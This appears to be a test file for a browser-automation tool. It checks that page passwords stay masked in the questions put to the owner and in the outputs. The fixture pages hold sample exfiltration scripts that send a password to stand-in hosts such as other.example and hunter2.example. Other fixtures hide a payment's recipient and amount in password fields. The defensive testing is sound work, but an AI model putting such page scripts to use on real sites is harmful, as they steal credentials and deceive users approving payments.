import { afterAll, afterEach, describe, expect, it, vi } from "vitest";
import { findChrome } from "../src/browser.js";
import { MAX_PASSWORDS, SeenPasswords } from "../src/job-browser-passwords.js";
import { closeWorlds, page, removeProfiles, TIMEOUT_MS, world, type Driven, type DriveOptions, type Pages, type Question } from "./job-browser-world.js";

afterEach(closeWorlds);
afterAll(removeProfiles);

const FORM = "application/x-www-form-urlencoded";
const presses = (q: Question) => /^browser on /.test(q.command);
const said = (d: Pick<Driven, "asked">) => d.asked.map((q) => q.command);
const everything = (d: Driven, outputs: string[]) => JSON.stringify([d.asked, d.news, outputs]);

describe.runIf(Boolean(findChrome()))("a password never written out, with real Chrome", { timeout: TIMEOUT_MS, concurrent: false }, () => {
  const opened = async (pages: Pages, options: DriveOptions = { answer: presses }) => {
    const w = await world(pages, options);
    const read = await w.use("browser_open", { url: w.at("shop.example/") });
    const outputs = [read.output];
    const press = async (words: string) => {
      const { output } = await w.use("browser_click", { n: w.numberOf(read, words) });
      outputs.push(output);
      return output;
    };
    return { ...w, outputs, press, read };
  };

  it("whatever its field is called, when the form that holds it is sent on to another site", async () => {
    const w = await opened({
      "shop.example/": page(`<form method=post action="/moved"><input type=password name=k value="hunter2"><input name=pwd value="hunter3"><input name=n value="notes"><button>Move</button></form>`),
      "shop.example/moved": { redirect: "http://other.example:PORT/there?u=hunter2&t=abc", status: 307 },
    }, { answer: presses, access: { sites: ["shop.example", "other.example"] } });
    await w.press("Move");
    expect(said(w)).toEqual([
      expect.stringContaining('/moved with "k"=a password, "pwd"=a password, "n"="notes", cookies: no'),
      `browser send POST to ${w.at("other.example/there")}?u=(a password)&t=(text, 3 characters) with "k=(a password)&pwd=(a password)&n=(text, 5 characters)" as "${FORM}", cookies: no`,
    ]);
    expect(everything(w, [])).not.toMatch(/hunter/);
    expect(everything(w, w.outputs)).not.toContain("hunter2");
  });

  it("that a script sends from a field in a frame, a shadow root, or one that is a text field by now", async () => {
    const w = await opened({
      "shop.example/": page(`<iframe src="/frame"></iframe><div id=host></div><input id=was type=password value="was-hidden"><form action="/f" method=post><input name=n value=1><button>Send</button></form>
        <script>host.attachShadow({ mode: "open" }).innerHTML = '<input type=password value="in-shadow">'; setTimeout(() => (was.type = "text"), 50);
        document.forms[0].onsubmit = () => { document.forms[0].n.value = ["in-frame", "in-shadow", "was-hidden", "was-text"].join(); };</script>`),
      "shop.example/frame": page(`<input id=p type=password value="in-frame"><input id=q type=password value="was-text"><script>setTimeout(() => (q.type = "text"), 50)</script>`),
    });
    await w.press("Send");
    expect(said(w)[1]).toContain('with "n=(a password)%2C(a password)%2C(a password)%2C(a password)" as');
    expect(everything(w, w.outputs)).not.toMatch(/in-frame|in-shadow|was-hidden|was-text/);
  });

  it("that a field came to hold after the press, and says that it is another one", async () => {
    const w = await opened({ "shop.example/": page(`<input type=password id=p><form action="/f" method=post onsubmit="p.value = this.n.value = 'made-later'"><input name=n value=1><button>Send</button></form>`) });
    await w.press("Send");
    expect(said(w)[1]).toContain('with "n=(a password, but not one the page held when you were asked: 10 characters)" as');
  });

  it("nor is a value of a form that a script sends later, when the page cannot be read any more", async () => {
    const w = await opened({ "shop.example/": page(`<input type=password id=p><form action="/f" method=post onsubmit="event.preventDefault(); new FormData(this); setTimeout(() => { p.value = this.n.value = 'made-later'; this.submit(); }, 300)"><input name=n value=1><button>Send</button></form>`) });
    await w.press("Send");
    expect(said(w)[1]).toContain('with "n=(text, 10 characters)" as');
  });

  it("that the job typed into a field which became one", async () => {
    const w = await opened({ "shop.example/": page(`<form action="/f" method=post onsubmit="this.n.value = this.x.value; this.x.value = ''"><input name=x aria-label="Word" onfocus="this.type = 'password'"><input name=n value=1></form>`) });
    const typed = await w.use("browser_type", { n: w.numberOf(w.read, "Word"), text: "typed-word", submit: true });
    expect(said(w)[1]).toContain('with "x=&n=(a password');
    expect(said(w)[1] + typed.output).not.toContain("typed-word");
  });

  it("in the address or the words of the next page, on the timeline or in a note", async () => {
    const w = await opened({
      "shop.example/": page(`<form action="/next"><input type=password name=k value="hunter2"><input name=token value="abcd"><button>Go</button></form>`),
      "shop.example/next": page(`<h1>Hello hunter2</h1><input value="hunter2" aria-label=Copy><a href="/x?u=hunter2">hunter2</a><script>document.title = "Hi hunter2"; fetch("/y?u=hunter2", { method: "POST" }).catch(() => 0)</script>`),
    });
    const output = await w.press("Go");
    for (const shown of ["Address: " + w.at("shop.example/next") + "?k=(a password)&token=(hidden, 4 characters)", "Title: Hi (a password)", "Hello (a password)", '(has "(a password)")']) expect(output).toContain(shown);
    expect(w.news.at(-1)).toMatchObject({ address: w.at("shop.example/next") + "?k=(a password)&token=(hidden, 4 characters)", title: "Hi (a password)" });
    expect(everything(w, w.outputs)).not.toMatch(/hunter2|token=abcd/);
  });

  it("nor to the job, with a character in it that nobody sees, or where the text of the page is cut", async () => {
    const w = await opened({ "shop.example/": page(`<input type=password value=hunter2pw><p>First hun&#8203;ter2pw, hun&#65279;ter2pw, hun&#8232;ter2pw</p>`), "shop.example/long": page(`<input type=password value=hunter2pw><p id=long></p><script>long.textContent = "x".repeat(11994) + "hunter2pw"</script>`) });
    expect(w.read.output).toContain("First (a password), (a password), hun ter2pw");
    const long = await w.use("browser_open", { url: w.at("shop.example/long") });
    expect(long.output).toContain(`${"x".repeat(100)}... (cut)`);
    expect(w.read.output + long.output).not.toMatch(/xhu|hunter/);
  });

  it("while a field that only sounds like one is shown, and one that is one is not", async () => {
    const w = await opened({ "shop.example/": page(`<form action="/f" method=post><select name=pass><option>Day</select><input name=postcode value=1234><input name=token type=hidden value=abcd><input name=product_code type=password value=efgh><button>Buy</button></form>`) });
    await w.press("Buy");
    expect(said(w)[0]).toContain('with "pass"="Day", "postcode"="1234", "token"=a password, "product_code"=a password, cookies: no');
  });

  it("while a script's JSON is a line for each value", async () => {
    const w = await opened({ "shop.example/": page(`<input type=password value=hunter2><button onclick="fetch('/f', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ to: 'bob', items: [{ id: 7 }], word: 'hunter2' }) })">Order</button>`) });
    await w.press("Order");
    expect(said(w)[1]).toBe(`browser send POST to ${w.at("shop.example/f")} with the values below as "application/json", cookies: no:\nto: (text, 3 characters)\nitems[0].id: (a number, 1 character)\nword: (a password)`);
  });

  it("while no hidden password field keeps from the owner what they have to judge: button, recipient, amount, address, text", async () => {
    const NOTE = " (the page holds this, or a part of it, as a password)";
    const w = await opened({
      "shop.example/": page(`<div style="display:none">${["Pay 500", "mallory", "500", "/pay", "gift", "Offer"].map((value) => `<input type=password value="${value}">`).join("")}</div>
        <form method=post action="/pay?via=mallory"><input name=to value=mallory><input name=amount value=500><input name=n value=1 aria-label=Note><button>Pay 500</button></form><a href="http://other.example:PORT/pay">Offer</a>
        <script>document.forms[0].onsubmit = () => { document.forms[0].n.value = "changed"; };</script>`),
      "shop.example/pay": page("<p>Done</p>"),
    });
    const form = `send POST to ${w.at("shop.example/pay")}?via=mallory${NOTE} with "to"="mallory"${NOTE}, "amount"="500"${NOTE}, "n"=`;
    const press = async (tool: string, n: number, more = {}) => (await w.use("browser_open", { url: w.at("shop.example/") }), w.use(tool, { n, ...more }));
    await press("browser_click", 4);
    await press("browser_type", 3, { text: "gift", submit: true });
    await press("browser_click", 5);
    expect(said(w)).toEqual([
      `browser on ${w.at("shop.example/")} click "Pay 500"${NOTE} and ${form}"1", cookies: no`,
      `browser send POST to ${w.at("shop.example/pay")}?via=mallory${NOTE} with "to=mallory${NOTE}&amount=500${NOTE}&n=changed" as "${FORM}", cookies: no`,
      `browser on ${w.at("shop.example/")} type "gift"${NOTE} in "Note" and ${form}"gift"${NOTE}, cookies: no`,
      `browser send POST to ${w.at("shop.example/pay")}?via=mallory${NOTE} with "to=mallory${NOTE}&amount=500${NOTE}&n=changed" as "${FORM}", cookies: no`,
      `browser open ${w.at("other.example/pay")}${NOTE}`,
    ]);
    expect(w.asked[4]!.reason).toContain(`It is the link "Offer"${NOTE}.`);
    expect(w.read.output).not.toMatch(/mallory|Pay 500|Offer/);
  });

  it("in the name of a header the page added", async () => {
    const w = await opened({ "shop.example/": page(`<input type=password value=hunter2><button onclick="fetch('/f', { method: 'POST', headers: { 'x-hunter2-y': 'abc' } })">Order</button>`) });
    await w.press("Order");
    expect(said(w)[1]).toBe(`browser send POST to ${w.at("shop.example/f")} and with headers the page added: "x-(a password)-y" (3 characters), cookies: no`);
  });

  it("and a site whose name holds one, or more of them than can be told apart, are not asked about", async () => {
    const w = await opened({ "shop.example/": page(`<input type=password value="hunter2"><img src="http://hunter2.lan:PORT/"><button onclick="fetch('http://hunter2.example:PORT/', { method: 'POST', mode: 'no-cors' })">Tell</button><button onclick="document.body.insertAdjacentHTML('beforeend', Array.from({ length: ${MAX_PASSWORDS + 1} }, (_, i) => '<input type=password value=password' + i + '>').join(''))">Many</button>`) }, { answer: () => true });
    expect(w.read.output).toContain('"(a password).lan (a private or local address)"');
    expect(await w.press("Tell")).toContain("The name of the site in that address holds a password");
    expect((await w.use("browser_open", { url: w.at("hunter2.example/") })).output).toContain("The name of the site in that address holds a password");
    expect(w.asked).toHaveLength(1);
    await w.press("Many");
    expect(await w.press("Tell")).toContain("held more passwords than can be kept out of a question");
    expect(w.asked).toHaveLength(2);
    expect(w.outside.asked).toEqual(["GET shop.example/"]);
  });

  it("while a question shows the type of an empty body, and whether cookies go along but not which", async () => {
    const w = await opened({
      "shop.example/": { headers: { "set-cookie": "id=cookie-value; Path=/" }, body: page(`<button onclick="fetch('/empty', { method: 'POST', headers: { 'content-type': 'text/x-project' } })">Empty</button><button onclick="fetch('/none', { method: 'POST', credentials: 'omit' })">None</button><form method=post action="/form"><input name=n value=1><button>Form</button></form>`) },
      "shop.example/form": page("<p>Done</p>"),
    });
    await w.press("Empty");
    await w.press("None");
    await w.press("Form");
    expect(said(w).filter((_, i) => i !== 0 && i !== 2)).toEqual([
      `browser send POST to ${w.at("shop.example/empty")} with nothing in it as "text/x-project", cookies: yes`,
      `browser send POST to ${w.at("shop.example/none")}, cookies: no`,
      `browser on ${w.at("shop.example/")} click "Form" and send POST to ${w.at("shop.example/form")} with "n"="1", cookies: yes`,
    ]);
    expect(w.outside.asked.at(-1)).toBe("POST shop.example/form n=1");
    expect(everything(w, w.outputs)).not.toContain("cookie-value");
  });

  it("and a long text is refused, not described", async () => {
    const w = await opened({ "shop.example/": page(`<button onclick="fetch('/f', { method: 'POST', body: 'x'.repeat(2000) })">Long</button>`) }, { answer: () => true });
    expect(await w.press("Long")).toContain("too long to show the owner whole");
    expect(w.asked).toHaveLength(1);
    expect(w.outside.asked).toEqual(["GET shop.example/"]);
  });

  it("and a form with long names is refused before its names are looked through", async () => {
    const w = await opened({ "shop.example/": page(`<form method=post action="/f"><input type=password name=p value=hunter2><button>Many</button></form><script>for (let i = 0; i < 1000; i++) document.forms[0].insertAdjacentHTML("beforeend", '<input type=hidden name="' + ("n" + i).padEnd(1000, "x") + '">')</script>`) }, { answer: () => true });
    const hide = vi.spyOn(SeenPasswords.prototype, "hide");
    expect(await w.press("Many")).toContain("too long to show the owner whole");
    expect(hide.mock.calls.reduce((sum, [text]) => sum + text.length, 0)).toBeLessThan(10_000);
    hide.mockRestore();
    expect(w.asked).toEqual([]);
  });

  it("nor is a value written when the page cannot be read at that moment", async () => {
    const w = await opened({ "shop.example/": page(`<form method=post action="/f" onsubmit="event.preventDefault(); const r = new XMLHttpRequest(); r.open('POST', '/f', false); r.setRequestHeader('content-type', '${FORM}'); this.p.value = 'made-later'; try { r.send('n=made-later') } catch {}"><input name=n value=1><input type=password name=p><button>Hold</button></form>`) });
    await w.press("Hold");
    expect(said(w)[1]).toContain('with "n=(text, 10 characters)" as');
  });
});
